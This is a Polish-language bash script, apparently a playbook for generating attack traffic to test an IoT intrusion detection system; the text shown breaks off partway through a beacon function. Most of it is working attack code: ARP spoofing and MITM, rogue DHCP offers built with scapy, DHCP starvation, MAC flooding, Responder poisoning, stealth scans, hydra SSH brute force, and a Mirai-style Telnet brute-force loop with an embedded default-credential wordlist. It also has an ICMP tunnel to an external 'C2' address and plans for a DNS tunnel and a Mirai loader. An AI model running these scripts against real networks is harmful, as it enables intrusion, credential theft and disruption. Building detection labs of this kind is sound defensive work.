#!/usr/bin/env bash
###############################################################################
#  IoT IDS Lab Playbook — Kali Linux
#  Wersja: 2.1  (IPv4-only; usunięto IPv6; dodano http-flood, dns-water-torture,
#                mirai-loader, coap-amplify; poprawione referencje historyczne)
#
#  UWAGA: Skrypt przeznaczony WYŁĄCZNIE do izolowanego laboratorium.
#  Uruchamiaj wyłącznie w sieci, której jesteś właścicielem.
#
#  Użycie:
#      sudo ./playbook.sh --list
#      sudo ./playbook.sh <scenariusz>
#      sudo ./playbook.sh -y <scenariusz>     # bez potwierdzenia
#      sudo ./playbook.sh --all               # cała sekwencja (bez destrukcyjnego L2)
#      sudo ./playbook.sh --all --with-l2     # cała sekwencja + destrukcyjne L2
#      sudo ./playbook.sh --block 4           # tylko wybrany blok (1-6)
#      sudo ./playbook.sh --check-deps
###############################################################################

# Skrypt używa tablic asocjacyjnych (bash 4+). Pod sh/dash daje "bad substitution",
# dlatego gdy ktoś uruchomi go przez `sh skrypt` — wymuszamy ponowny start w bash:
if [ -z "${BASH_VERSION:-}" ]; then exec bash "$0" "$@"; fi

set -uo pipefail

# ============================================================================
#  KONFIGURACJA  (domyślne wartości = topologia labu; nadpisz zmiennymi env)
# ============================================================================
LAB_IFACE="${LAB_IFACE:-eth0}"
TARGET_IP="${TARGET_IP:-192.168.30.50}"              # ofiara IoT (Klimatyzacja)
GATEWAY_IP="${GATEWAY_IP:-192.168.30.1}"
SUBNET="${SUBNET:-192.168.30.0/24}"                  # VLAN IoT
OFFICE_SUBNET="${OFFICE_SUBNET:-192.168.20.0/24}"    # inny VLAN (East-West)
LATERAL_SCAN_RANGE="${LATERAL_SCAN_RANGE:-192.168.20.1-20}"  # zakres skanu lateral (mniej alertów niż cały /24)
VICTIM_IP="${VICTIM_IP:-192.168.10.20}"
LEGAL_MAC="${LEGAL_MAC:-AA:BB:CC:DD:EE:FF}"
LEGAL_DEVICE_IP="${LEGAL_DEVICE_IP:-}"               # IP legalnego urządzenia (opcjonalnie)
FAKE_TTL="${FAKE_TTL:-128}"
EXTERNAL_IP="${EXTERNAL_IP:-192.55.100.10}"          # serwer C2 w chmurze WAN
EXFIL_PORT="${EXFIL_PORT:-4444}"
BEACON_PORT="${BEACON_PORT:-8080}"
DNS_TUNNEL_DOMAIN="${DNS_TUNNEL_DOMAIN:-tunnel.twojadomena.lab}"
DNS_TUNNEL_PASSWORD="${DNS_TUNNEL_PASSWORD:-ExfilPassword}"
WATER_TORTURE_DOMAIN="${WATER_TORTURE_DOMAIN:-ofiara-dns.lab}"   # autorytatywna domena ofiary
WATER_TORTURE_COUNT="${WATER_TORTURE_COUNT:-80}"
LOADER_PORT="${LOADER_PORT:-80}"                     # port serwera plików C2 (mirai-loader)
LOADER_BIN="${LOADER_BIN:-/bins/mirai.arm7}"         # ścieżka binarki (rozszerzenie = architektura)
FLOOD_DURATION="${FLOOD_DURATION:-10}"        # floody/DoS (SYN/UDP/ICMP/TTL1/GRE/HTTP/ARP/DHCP/MAC)
BRUTE_DURATION="${BRUTE_DURATION:-30}"        # brute-force SSH/Telnet (wolniejsze niż flood)
TUNNEL_DURATION="${TUNNEL_DURATION:-15}"      # iodine / DNS tunnel
BEACON_INTERVAL="${BEACON_INTERVAL:-60}"
BEACON_COUNT="${BEACON_COUNT:-10}"
EXFIL_MB="${EXFIL_MB:-50}"
BRUTE_MAX_ATTEMPTS="${BRUTE_MAX_ATTEMPTS:-200}"

# --- Tryb sekwencyjny (--all / --block) ---
SEQ_GAP="${SEQ_GAP:-5}"          # pauza [s] między scenariuszami (by IDS rozdzielił alerty)
RUN_WITH_L2=0                    # 1 = dołącz destrukcyjne L2 do --all (ustawiane flagą --with-l2)
# Scenariusze zostawiające trwały stan w sieci — pomijane w --all bez --with-l2:
L2_BLOCK="shadow-mac-ttl arp-spoof arp-restore dhcp-starvation dhcp-rogue mac-flood responder"

LOG_DIR="${LOG_DIR:-$(pwd)/logs}"
mkdir -p "$LOG_DIR"
LOG_FILE="$LOG_DIR/playbook-$(date +%Y%m%d-%H%M%S).log"
IOT_WORDLIST="$LOG_DIR/iot-creds.txt"

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
BLUE='\033[0;34m'; CYAN='\033[0;36m'; BOLD='\033[1m'; NC='\033[0m'

log()      { echo -e "${CYAN}[*]${NC} $*" | tee -a "$LOG_FILE"; }
ok()       { echo -e "${GREEN}[+]${NC} $*" | tee -a "$LOG_FILE"; }
warn()     { echo -e "${YELLOW}[!]${NC} $*" | tee -a "$LOG_FILE"; }
err()      { echo -e "${RED}[-]${NC} $*" | tee -a "$LOG_FILE" >&2; }
attack()   { echo -e "${BOLD}${BLUE}=== ATAK: $* ===${NC}" | tee -a "$LOG_FILE"; }
artifact() { echo -e "${YELLOW}    ARTEFAKT IDS: $*${NC}" | tee -a "$LOG_FILE"; }

SKIP_CONFIRM=0

# ============================================================================
#  CLEANUP TRAP
# ============================================================================
declare -a CLEANUP_ACTIONS=()
cleanup() {
    local rc=$?
    if [[ ${#CLEANUP_ACTIONS[@]} -gt 0 ]]; then
        warn "Sprzątanie po przerwaniu (rc=$rc)..."
        for action in "${CLEANUP_ACTIONS[@]}"; do
            log "  cleanup: $action"
            eval "$action" 2>/dev/null || true
        done
    fi
    # Zabij procesy potomne (arpspoof, responder itd.)
    jobs -p 2>/dev/null | xargs -r kill 2>/dev/null || true
    exit $rc
}
trap cleanup EXIT INT TERM

# ============================================================================
#  HELPERY
# ============================================================================
confirm() {
    [[ "$SKIP_CONFIRM" == "1" ]] && return 0
    echo -e "${YELLOW}[!] $1${NC}"
    read -rp "    Kontynuować? [t/N] " ans
    [[ "$ans" =~ ^[tTyY]$ ]] && return 0
    warn "Przerwano przez użytkownika."
    exit 0
}

require_root() {
    [[ $EUID -eq 0 ]] && return 0
    err "Ten scenariusz wymaga uprawnień root. Uruchom: sudo $0 ..."
    exit 1
}

require_cmd() {
    local cmd="$1" pkg="${2:-$1}"
    command -v "$cmd" >/dev/null 2>&1 && return 0
    err "Brak narzędzia '$cmd'. Zainstaluj: sudo apt install $pkg"
    return 1
}

require_scapy() {
    python3 -c "import scapy" 2>/dev/null && return 0
    err "Brak scapy. Zainstaluj: sudo apt install python3-scapy"
    return 1
}

create_iot_wordlist() {
    [[ -f "$IOT_WORDLIST" ]] && return 0
    cat > "$IOT_WORDLIST" <<'EOF'
root
admin
1234
12345
123456
password
admin1234
root1234
xc3511
vizxv
888888
xmhdipc
juantech
default
system
support
user
pass
password1
root
1234567890
54321
anko
hi3518
dreambox
service
supervisor
guest
administrator
Admin
root123
adminadmin
1234admin
zlxx
zlxx.
system99
7ujMko0admin
meinsm
cat1029
apad
realtek
solokey
calvin
changeme
telecomadmin
password123
88888888
123qwe
1q2w3e
ipcam
cam
camera
admin1
admin2
root1
root2
superadmin
EOF
    ok "Utworzono wordlistę IoT: $IOT_WORDLIST (62 pary)"
}

get_my_ip() {
    ip -4 addr show "$LAB_IFACE" 2>/dev/null | grep -oP 'inet \K[\d.]+' | head -1
}

# ============================================================================
#  METADANE SCENARIUSZY
# ============================================================================
declare -A SCEN_DESC SCEN_REF SCEN_BLOCK

SCEN_BLOCK[shadow-mac-ttl]="1-L2"; SCEN_DESC[shadow-mac-ttl]="Klonowanie MAC + zmiana TTL stosu TCP/IP"; SCEN_REF[shadow-mac-ttl]="NASA JPL 2018 (potwierdzone); kasyno 2017 (medialne, niepotwierdzone)"
SCEN_BLOCK[arp-spoof]="1-L2";      SCEN_DESC[arp-spoof]="ARP Spoofing / MITM (z ip_forward)";              SCEN_REF[arp-spoof]="LAN Turtle / Responder"
SCEN_BLOCK[arp-restore]="1-L2";    SCEN_DESC[arp-restore]="Przywrócenie poprawnych wpisów ARP (Scapy)";     SCEN_REF[arp-restore]="—"
SCEN_BLOCK[dhcp-starvation]="1-L2";SCEN_DESC[dhcp-starvation]="DHCP Starvation";                            SCEN_REF[dhcp-starvation]="Rogue DHCP / MITM"
SCEN_BLOCK[dhcp-rogue]="1-L2";     SCEN_DESC[dhcp-rogue]="Rogue DHCP Server";                             SCEN_REF[dhcp-rogue]="Rogue DHCP + Responder"
SCEN_BLOCK[mac-flood]="1-L2";      SCEN_DESC[mac-flood]="MAC Flooding (CAM Table Overflow)";              SCEN_REF[mac-flood]="macof / dsniff"
SCEN_BLOCK[responder]="1-L2";      SCEN_DESC[responder]="LLMNR/NBT-NS/mDNS poisoning";                    SCEN_REF[responder]="Responder / LAN Turtle"

SCEN_BLOCK[arp-sweep]="2-RECON";   SCEN_DESC[arp-sweep]="ARP Sweep podsieci";                             SCEN_REF[arp-sweep]="nmap -sn, netdiscover"
SCEN_BLOCK[syn-scan]="2-RECON";    SCEN_DESC[syn-scan]="TCP SYN Scan";                                    SCEN_REF[syn-scan]="nmap -sS"
SCEN_BLOCK[stealth-null]="2-RECON";SCEN_DESC[stealth-null]="Null Scan (brak flag)";                        SCEN_REF[stealth-null]="nmap -sN"
SCEN_BLOCK[stealth-fin]="2-RECON"; SCEN_DESC[stealth-fin]="FIN Scan";                                    SCEN_REF[stealth-fin]="nmap -sF"
SCEN_BLOCK[stealth-xmas]="2-RECON";SCEN_DESC[stealth-xmas]="XMAS Scan (FIN+PSH+URG)";                    SCEN_REF[stealth-xmas]="nmap -sX"
SCEN_BLOCK[udp-scan]="2-RECON";    SCEN_DESC[udp-scan]="UDP Scan";                                        SCEN_REF[udp-scan]="nmap -sU"
SCEN_BLOCK[brute-ssh]="2-RECON";   SCEN_DESC[brute-ssh]="Brute-force SSH (timeout + krótka lista)";       SCEN_REF[brute-ssh]="Mirai 2016 (port 22)"
SCEN_BLOCK[brute-telnet]="2-RECON";SCEN_DESC[brute-telnet]="Brute-force Telnet (Mirai-style)";              SCEN_REF[brute-telnet]="Mirai 2016 (port 23/2323)"

SCEN_BLOCK[icmp-tunnel]="3-C2";    SCEN_DESC[icmp-tunnel]="ICMP Tunneling (losowy payload, wysoka entropia)"; SCEN_REF[icmp-tunnel]="ptunnel / icmpsh"
SCEN_BLOCK[dns-tunnel]="3-C2";     SCEN_DESC[dns-tunnel]="DNS Tunneling (iodine)";                          SCEN_REF[dns-tunnel]="iodine, dnscat2"
SCEN_BLOCK[beacon]="3-C2";         SCEN_DESC[beacon]="Beaconing C2 (pełna sesja TCP)";                    SCEN_REF[beacon]="VPNFilter 2018 (stage 1, C2 via Photobucket/EXIF)"
SCEN_BLOCK[exfil-burst]="3-C2";    SCEN_DESC[exfil-burst]="Eksfiltracja wolumetryczna";                    SCEN_REF[exfil-burst]="NASA JPL 2018 (rogue RPi pivot)"
SCEN_BLOCK[mirai-loader]="3-C2";   SCEN_DESC[mirai-loader]="Pobranie i uruchomienie payloadu po kompromitacji"; SCEN_REF[mirai-loader]="Mirai 2016 (faza loader: wget/tftp + exec)"

SCEN_BLOCK[syn-flood]="4-DOS";     SCEN_DESC[syn-flood]="SYN Flood";                                       SCEN_REF[syn-flood]="Mirai 2016 / Meris 2021"
SCEN_BLOCK[udp-flood]="4-DOS";     SCEN_DESC[udp-flood]="UDP Flood";                                       SCEN_REF[udp-flood]="Mirai 2016 UDP flood"
SCEN_BLOCK[icmp-flood]="4-DOS";    SCEN_DESC[icmp-flood]="ICMP Flood";                                     SCEN_REF[icmp-flood]="Klasyczny ICMP flood"
SCEN_BLOCK[http-flood]="4-DOS";    SCEN_DESC[http-flood]="HTTP GET Flood (L7)";                            SCEN_REF[http-flood]="Mirai 2016 / Meris 2021 (L7)"
SCEN_BLOCK[dns-water-torture]="4-DOS";SCEN_DESC[dns-water-torture]="DNS Water Torture (losowe subdomeny)"; SCEN_REF[dns-water-torture]="Mirai 2016 (DNS Water Torture)"
SCEN_BLOCK[ttl1-flood]="4-DOS";    SCEN_DESC[ttl1-flood]="Control Plane Flood (TTL=1, cel za bramą)";     SCEN_REF[ttl1-flood]="Control plane exhaustion"
SCEN_BLOCK[overlap-frags]="4-DOS"; SCEN_DESC[overlap-frags]="Nakładające się fragmenty IP (z UDP)";        SCEN_REF[overlap-frags]="Ripple20 2020 (CVE-2020-11896/-11897)"
SCEN_BLOCK[ip-in-ip]="4-DOS";      SCEN_DESC[ip-in-ip]="IP-in-IP (proto 4)";                               SCEN_REF[ip-in-ip]="Ripple20 2020 (CVE-2020-11896/-11900)"
SCEN_BLOCK[gre]="4-DOS";           SCEN_DESC[gre]="GRE IP Flood (proto 47)";                               SCEN_REF[gre]="Mirai 2016 (GRE IP Flood)"
SCEN_BLOCK[mirai-scan]="4-DOS";    SCEN_DESC[mirai-scan]="Mirai stateless SYN scan (send batch)";          SCEN_REF[mirai-scan]="Mirai 2016, Okiru, Satori, Mozi"

SCEN_BLOCK[mqtt-anon]="5-IOT";     SCEN_DESC[mqtt-anon]="MQTT anonimowy + wildcard subscribe '#'";         SCEN_REF[mqtt-anon]="Niezabezpieczone brokery MQTT"
SCEN_BLOCK[modbus-scan]="5-IOT";   SCEN_DESC[modbus-scan]="Modbus/TCP discover (port 502)";               SCEN_REF[modbus-scan]="VPNFilter 2018 (moduł 'ps' / Modbus)"
SCEN_BLOCK[rtsp-probe]="5-IOT";    SCEN_DESC[rtsp-probe]="RTSP OPTIONS (kamery IP)";                      SCEN_REF[rtsp-probe]="Botnety kamer IP"
SCEN_BLOCK[ssdp-amplify]="5-IOT";  SCEN_DESC[ssdp-amplify]="SSDP M-SEARCH unicast + spoofed src_ip (DRDoS)"; SCEN_REF[ssdp-amplify]="UPnP/SSDP amplification"
SCEN_BLOCK[coap-amplify]="5-IOT";  SCEN_DESC[coap-amplify]="CoAP /.well-known/core (amplifikacja)";        SCEN_REF[coap-amplify]="CoAP reflection/amplification"

SCEN_BLOCK[lateral-movement]="6-LAT";SCEN_DESC[lateral-movement]="Ruch East-West (IoT → inny VLAN)";      SCEN_REF[lateral-movement]="Ruch boczny po kompromitacji IoT"

# Uporządkowana kolejność uruchamiania (tablice asocjacyjne NIE zachowują kolejności)
declare -A BLOCK_SCENARIOS
BLOCK_SCENARIOS[1]="shadow-mac-ttl arp-spoof arp-restore dhcp-starvation dhcp-rogue mac-flood responder"
BLOCK_SCENARIOS[2]="arp-sweep syn-scan stealth-null stealth-fin stealth-xmas udp-scan brute-ssh brute-telnet"
BLOCK_SCENARIOS[3]="icmp-tunnel dns-tunnel beacon exfil-burst mirai-loader"
BLOCK_SCENARIOS[4]="syn-flood udp-flood icmp-flood http-flood dns-water-torture ttl1-flood overlap-frags ip-in-ip gre mirai-scan"
BLOCK_SCENARIOS[5]="mqtt-anon modbus-scan rtsp-probe ssdp-amplify coap-amplify"
BLOCK_SCENARIOS[6]="lateral-movement"

# ============================================================================
#  POMOC / LISTA / DEPS
# ============================================================================
usage() {
    cat <<EOF
${BOLD}IoT IDS Lab Playbook v2.1 (IPv4)${NC}

Użycie: sudo $0 [opcje] <scenariusz>

Opcje:
  -l, --list         Lista scenariuszy
  -c, --check-deps   Sprawdzenie narzędzi
  -y, --yes          Pomiń potwierdzenia
      --all          Uruchom całą sekwencję po kolei (pomija destrukcyjne L2)
      --with-l2      Razem z --all: dołącz destrukcyjne L2 (ARP/DHCP/MAC/responder)
      --block N      Uruchom tylko blok N (1=L2, 2=Recon, 3=C2, 4=DoS, 5=IoT, 6=Lateral)
  -h, --help         Pomoc

Przykłady:
  sudo $0 --list
  sudo $0 shadow-mac-ttl
  sudo $0 --all
  sudo $0 --all --with-l2
  sudo $0 --block 4
  sudo SEQ_GAP=10 BEACON_INTERVAL=5 $0 --all
  sudo TARGET_IP=192.168.30.50 EXTERNAL_IP=192.55.100.10 $0 ttl1-flood
EOF
}

list_scenarios() {
    local block names name
    for block in 1-L2 2-RECON 3-C2 4-DOS 5-IOT 6-LAT; do
        case "$block" in
            1-L2)    echo -e "${BOLD}${BLUE}Blok 1 — Dostęp i L2${NC}";;
            2-RECON) echo -e "\n${BOLD}${BLUE}Blok 2 — Rekonesans${NC}";;
            3-C2)    echo -e "\n${BOLD}${BLUE}Blok 3 — C2, eksfiltracja i post-exploitation${NC}";;
            4-DOS)   echo -e "\n${BOLD}${BLUE}Blok 4 — DoS (L3/L4/L7)${NC}";;
            5-IOT)   echo -e "\n${BOLD}${BLUE}Blok 5 — Protokoły IoT L7${NC}";;
            6-LAT)   echo -e "\n${BOLD}${BLUE}Blok 6 — Ruch boczny${NC}";;
        esac
        for name in "${!SCEN_BLOCK[@]}"; do
            [[ "${SCEN_BLOCK[$name]}" == "$block" ]] || continue
            printf "  ${GREEN}%-18s${NC} %s\n" "$name" "${SCEN_DESC[$name]}"
            printf "  %-18s ${CYAN}└─ %s${NC}\n" "" "${SCEN_REF[$name]}"
        done
    done
    echo
    echo -e "Uruchom: ${BOLD}sudo $0 <nazwa>${NC}"
}

check_deps() {
    log "Sprawdzam narzędzia..."
    local missing=0 pair cmd pkg
    for pair in "hping3:hping3" "nmap:nmap" "arpspoof:dsniff" "macof:dsniff" \
                "macchanger:macchanger" "yersinia:yersinia" "responder:responder" \
                "hydra:hydra" "iodine:iodine" "arping:iputils-arping" \
                "nc:netcat-openbsd" "curl:curl" "mosquitto_sub:mosquitto-clients" \
                "python3:python3"; do
        cmd="${pair%%:*}"; pkg="${pair##*:}"
        if command -v "$cmd" >/dev/null 2>&1; then
            ok "$cmd ($pkg)"
        else
            warn "$cmd BRAK  →  sudo apt install $pkg"
            missing=$((missing+1))
        fi
    done
    if python3 -c "import scapy" 2>/dev/null; then ok "python3-scapy"; else
        warn "scapy BRAK  →  sudo apt install python3-scapy"; missing=$((missing+1)); fi
    echo
    [[ $missing -eq 0 ]] && ok "Wszystkie narzędzia dostępne." || warn "Brakuje $missing."
}

# ============================================================================
#  BLOK 1 — L2
# ============================================================================
scn_shadow_mac_ttl() {
    require_root
    require_cmd macchanger || return 1
    require_cmd hping3 || return 1
    attack "shadow-mac-ttl  (Shadow IoT: MAC clone + inny TTL)"
    warn "Referencja: NASA JPL 2018 potwierdzone; historia 'akwarium w kasynie 2017' jest medialna i technicznie niepotwierdzona."

    local my_ip; my_ip=$(get_my_ip)
    if [[ -n "$LEGAL_DEVICE_IP" && "$my_ip" == "$LEGAL_DEVICE_IP" ]]; then
        err "Konflikt IP: Kali ma $my_ip, to samo co legalne urządzenie."
        err "Ustaw LAB_IFACE inny IP lub odłącz urządzenie. Przerywam."
        return 1
    fi
    warn "UWAGA: Aby uniknąć flappingu MAC, odłącz fizycznie legalne urządzenie ($LEGAL_MAC)."

    local orig_mac; orig_mac=$(cat "/sys/class/net/$LAB_IFACE/address")
    log "Oryginalny MAC: $orig_mac → nowy: $LEGAL_MAC (TTL=$FAKE_TTL)"
    confirm "Zmieniam MAC i wysyłam pakiety z TTL=$FAKE_TTL. Kontynuować?"

    ip link set dev "$LAB_IFACE" down
    macchanger -m "$LEGAL_MAC" "$LAB_IFACE"
    ip link set dev "$LAB_IFACE" up
    CLEANUP_ACTIONS+=("ip link set dev $LAB_IFACE down; macchanger -m $orig_mac $LAB_IFACE; ip link set dev $LAB_IFACE up")

    artifact "Ten sam MAC co legalne urządzenie, ale IP.ttl różny od historycznego"
    # Detektor TtlFingerprintDetector trzyma baseline per (IP, MAC) i alarmuje dopiero przy ZMIANIE
    # klasy TTL tej samej tożsamości. Najpierw ustalamy baseline naturalnym TTL=64 (Linux),
    # potem nagle zmieniamy na $FAKE_TTL - to wyzwala DEVICE_FINGERPRINT_CHANGE.
    log "Faza 1/2: baseline z naturalnym TTL (Linux=64) dla pary IP+MAC"
    hping3 -S -p 80 -c 3 -i u200000 "$GATEWAY_IP"            # bez -t => TTL 64 => baseline
    sleep 1
    log "Faza 2/2: nagła zmiana TTL=$FAKE_TTL (inny OS) => zmiana odcisku"
    hping3 -S -p 80 -t "$FAKE_TTL" -c 5 -i u200000 "$GATEWAY_IP"
    ok "Zakończono (MAC zostanie przywrócony przez trap)."
}

scn_arp_spoof() {
    require_root
    require_cmd arpspoof dsniff || return 1
    attack "arp-spoof  (MITM z ip_forward)"

    local orig_fwd; orig_fwd=$(sysctl -n net.ipv4.ip_forward)
    if [[ "$orig_fwd" != "1" ]]; then
        sysctl -w net.ipv4.ip_forward=1 >/dev/null
        CLEANUP_ACTIONS+=("sysctl -w net.ipv4.ip_forward=$orig_fwd >/dev/null")
        ok "Włączono ip_forward (zostanie przywrócone)."
    fi

    artifact "Nieproszone ARP Reply (op=2) bez poprzedzającego Request; zmiana mapowania IP→MAC dla $GATEWAY_IP i $VICTIM_IP; jeden MAC (atakującego) nagle 'właścicielem' dwóch różnych IP jednocześnie"
    confirm "ARP spoof przez ${FLOOD_DURATION}s (MITM aktywny). Kontynuować?"

    timeout --signal=INT "$FLOOD_DURATION" arpspoof -i "$LAB_IFACE" -t "$VICTIM_IP" "$GATEWAY_IP" & local p1=$!
    timeout --signal=INT "$FLOOD_DURATION" arpspoof -i "$LAB_IFACE" -t "$GATEWAY_IP" "$VICTIM_IP" & local p2=$!
    wait "$p1" "$p2" 2>/dev/null || true
    ok "ARP spoof zakończony. Uruchom 'arp-restore' dla pewności."
}

scn_arp_restore() {
    require_root
    require_scapy || return 1
    attack "arp-restore  (Scapy — jawny hwsrc)"

    local gw_mac v_mac
    gw_mac=$(ip neigh show "$GATEWAY_IP" | awk '{print $5; exit}')
    v_mac=$(ip neigh show "$VICTIM_IP"  | awk '{print $5; exit}')
    [[ -z "${gw_mac:-}" || -z "${v_mac:-}" ]] && {
        err "Brak wpisów ARP. Sprawdź: ip neigh show"; return 1; }

    log "gw_mac=$gw_mac  v_mac=$v_mac"
    artifact "Poprawne ARP Reply: IP bramy ↔ prawdziwy MAC bramy"
    confirm "Wyślę poprawne ARP Reply. Kontynuować?"

    python3 - "$LAB_IFACE" "$VICTIM_IP" "$v_mac" "$GATEWAY_IP" "$gw_mac" <<'PY'
import sys
from scapy.all import ARP, Ether, sendp, conf
iface, v_ip, v_mac, gw_ip, gw_mac = sys.argv[1:6]
# Do ofiary: "brama ma gw_mac"
sendp(Ether(dst=v_mac)/ARP(op=2, psrc=gw_ip, hwsrc=gw_mac, pdst=v_ip, hwdst=v_mac),
      iface=iface, count=5, verbose=0)
# Do bramy: "ofiara ma v_mac"
sendp(Ether(dst=gw_mac)/ARP(op=2, psrc=v_ip, hwsrc=v_mac, pdst=gw_ip, hwdst=gw_mac),
      iface=iface, count=5, verbose=0)
print(f"[+] Wysłano 5+5 poprawnych ARP Reply z jawnym hwsrc")
PY
    ok "ARP przywrócone. Weryfikuj: ip neigh show"
}

scn_dhcp_starvation() {
    require_root
    require_cmd yersinia || return 1
    attack "dhcp-starvation"
    artifact "Setki DHCP Discover z losowych MAC w krótkim czasie"
    confirm "DHCP starvation ${FLOOD_DURATION}s. Kontynuować?"
    timeout -k 3 "$FLOOD_DURATION" yersinia dhcp -attack 1 -interface "$LAB_IFACE"
    ok "Zakończono."
}

scn_dhcp_rogue() {
    require_root
    require_scapy || return 1
    # yersinia -attack 2 (rogue server) nie działa w trybie CLI ("needs 9 parameters"),
    # więc wystawiamy fałszywy DHCP Offer przez scapy - server-id spoza zaufanych bram.
    local rogue_ip="${ROGUE_DHCP_IP:-192.168.30.66}"
    attack "dhcp-rogue (scapy - fałszywy serwer DHCP)"
    artifact "DHCP Offer z nieautoryzowanego serwera $rogue_ip (server-id spoza TRUSTED_DHCP_SERVERS)"
    warn "Wystawiasz fałszywy DHCP Offer (broadcast). Serwer: $rogue_ip. Wyizoluj ofiarę!"
    confirm "Rogue DHCP: 5x Offer broadcast z server-id $rogue_ip. Kontynuować?"
    python3 - "$LAB_IFACE" "$rogue_ip" <<'PY'
import sys
from scapy.all import Ether, IP, UDP, BOOTP, DHCP, sendp
iface, rogue = sys.argv[1], sys.argv[2]
offer = (Ether(src="de:ad:be:ef:00:66", dst="ff:ff:ff:ff:ff:ff")/
         IP(src=rogue, dst="255.255.255.255")/
         UDP(sport=67, dport=68)/
         BOOTP(op=2, yiaddr="192.168.30.123", siaddr=rogue,
               chaddr=bytes.fromhex("001122334455")+b"\x00"*10)/
         DHCP(options=[("message-type", "offer"), ("server_id", rogue),
                       ("subnet_mask", "255.255.255.0"), ("router", rogue),
                       ("name_server", rogue), ("lease_time", 600), "end"]))
sendp(offer, iface=iface, count=5, inter=0.3, verbose=0)
print(f"[+] Wyslano 5x DHCP Offer (server-id {rogue}) broadcastem")
PY
    ok "Zakończono."
}

scn_mac_flood() {
    require_root
    require_cmd macof dsniff || return 1
    attack "mac-flood"
    artifact "Setki losowych src_mac, często z nieistniejącymi OUI"
    confirm "MAC flood ${FLOOD_DURATION}s. Kontynuować?"
    timeout -k 3 "$FLOOD_DURATION" macof -i "$LAB_IFACE"
    ok "Zakończono."
}

scn_responder() {
    require_root
    require_cmd responder || return 1
    attack "responder"
    artifact "Odpowiedzi LLMNR/NBT-NS/mDNS w imieniu innych hostów"
    confirm "Responder ${FLOOD_DURATION}s. Kontynuować?"
    timeout -k 3 "$FLOOD_DURATION" responder -I "$LAB_IFACE" -wv
    ok "Zakończono."
}

# ============================================================================
#  BLOK 2 — REKONESANS
# ============================================================================
scn_arp_sweep() {
    require_root
    require_cmd nmap || return 1
    attack "arp-sweep"
    artifact "Seria ARP Request do wszystkich hostów podsieci"
    nmap -sn -T4 "$SUBNET"
    ok "Zakończono."
}

scn_syn_scan() {
    require_root; require_cmd nmap || return 1
    attack "syn-scan"
    artifact "Wysoki SYN/ACK ratio, brak pełnych sesji"
    nmap -sS -Pn -T4 -p 1-1024 --host-timeout 60s "$TARGET_IP"
    ok "Zakończono."
}

scn_stealth_null() {
    require_root; require_cmd nmap || return 1
    attack "stealth-null"
    artifact "TCP z 0 flag — niezgodne z RFC 793"
    nmap -sN -Pn -T4 -p 1-1024 --host-timeout 60s "$TARGET_IP"
    ok "Zakończono."
}

scn_stealth_fin() {
    require_root; require_cmd nmap || return 1
    attack "stealth-fin"
    artifact "TCP z tylko FIN"
    nmap -sF -Pn -T4 -p 1-1024 --host-timeout 60s "$TARGET_IP"
    ok "Zakończono."
}

scn_stealth_xmas() {
    require_root; require_cmd nmap || return 1
    attack "stealth-xmas"
    artifact "TCP FIN+PSH+URG — niedozwolone w RFC 793"
    nmap -sX -Pn -T4 -p 22,80,443 --host-timeout 30s "$TARGET_IP"
    ok "Zakończono."
}

scn_udp_scan() {
    require_root; require_cmd nmap || return 1
    attack "udp-scan"
    # IDS wykrywa skan po >=30 unikalnych portach (scan_unique_ports). 4 porty = poniżej progu
    # i NIE wygeneruje alertu, dlatego skanujemy 50 najpopularniejszych portów UDP.
    artifact "UDP do wielu (>=30) portów + ICMP Port Unreachable"
    nmap -sU -Pn --top-ports 50 -T4 --host-timeout 90s "$TARGET_IP"
    ok "Zakończono."
}

scn_brute_ssh() {
    require_root; require_cmd hydra || return 1
    create_iot_wordlist
    attack "brute-ssh (krótka lista IoT + timeout)"
    artifact "Powtarzające się krótkie sesje TCP na port 22, stały mały wolumen"
    confirm "Brute-force SSH, max ${BRUTE_MAX_ATTEMPTS} prób, timeout ${BRUTE_DURATION}s. Kontynuować?"
    timeout "$BRUTE_DURATION" hydra -l root -P "$IOT_WORDLIST" -t 8 -f \
        -e nsr "ssh://$TARGET_IP" || warn "Hydra przerwana timeoutem (OK dla testu)."
    ok "Zakończono."
}

scn_brute_telnet() {
    require_root
    create_iot_wordlist
    attack "brute-telnet (Mirai-style)"
    artifact "Powtarzające się krótkie sesje TCP na port 23/2323 z próbami logowania"
    warn "Hydra na telnecie jest zawodna (timeouty) - używamy pętli Mirai-style (socket + creds)."
    confirm "Brute-force Telnet root + lista IoT (szybkie sesje). Kontynuować?"
    python3 - "$TARGET_IP" "$IOT_WORDLIST" <<'PY'
import socket, sys, time
target, wl = sys.argv[1], sys.argv[2]
with open(wl, errors="ignore") as f:
    creds = [l.strip() for l in f if l.strip()]
tried = 0
for pw in creds:
    try:
        s = socket.create_connection((target, 23), timeout=2)
        try:
            s.recv(256)
        except Exception:
            pass
        s.sendall(b"root\r\n")                             # login
        time.sleep(0.05)
        s.sendall(pw.encode(errors="ignore") + b"\r\n")    # haslo
        time.sleep(0.05)
        s.close()
        tried += 1
    except Exception:
        pass
print(f"[+] Telnet brute: {tried} prob logowania root:<lista> do {target}:23")
PY
    ok "Zakończono."
}

# ============================================================================
#  BLOK 3 — C2, EKSFILTRACJA I POST-EXPLOITATION
# ============================================================================
scn_icmp_tunnel() {
    require_root
    require_scapy || return 1
    attack "icmp-tunnel (losowy payload, wysoka entropia)"
    log "Cel: $EXTERNAL_IP | 50 pkt × 300 B losowych danych | 200 ms interwał"
    artifact "Payload ICMP > 150 B, wysoka entropia Shannona (>5.5/8), asymetria Request/Reply"
    confirm "ICMP tunnel (~10s, bez floodu). Kontynuować?"
    python3 - "$EXTERNAL_IP" <<'PY'
import os, sys, time
from scapy.all import IP, ICMP, Raw, send
target = sys.argv[1]
for i in range(50):
    pkt = IP(dst=target)/ICMP()/Raw(load=os.urandom(300))
    send(pkt, verbose=0)
    time.sleep(0.2)
print("[+] Wysłano 50 pakietów ICMP z losowym payloadem")
PY
    ok "Zakończono."
}

scn_dns_tunnel() {
    require_root
    require_cmd iodine || return 1
    attack "dns-tunnel"
    artifact "Długie subdomeny, wysoka entropia, TXT/NULL/CNAME, wysoki NXDOMAIN"
    warn "Wymaga serwera 'iodined' na $DNS_TUNNEL_DOMAIN"
    confirm "iodine klient przez ${TUNNEL_DURATION}s. Kontynuować?"
    timeout "$TUNNEL_DURATION" iodine -f -P "$DNS_TUNNEL_PASSWORD" "$DNS_TUNNEL_DOMAIN" || true
    ok "Zakończono."
}

scn_beacon() {
    require_root
    require_cmd python3 || return 1
    attack "beacon (pełna sesja TCP)"
    log "Cel: $EXTERNAL_IP:$BEACON_PORT | $BEACON_COUNT × co ${BEACON_INTERVAL}s"
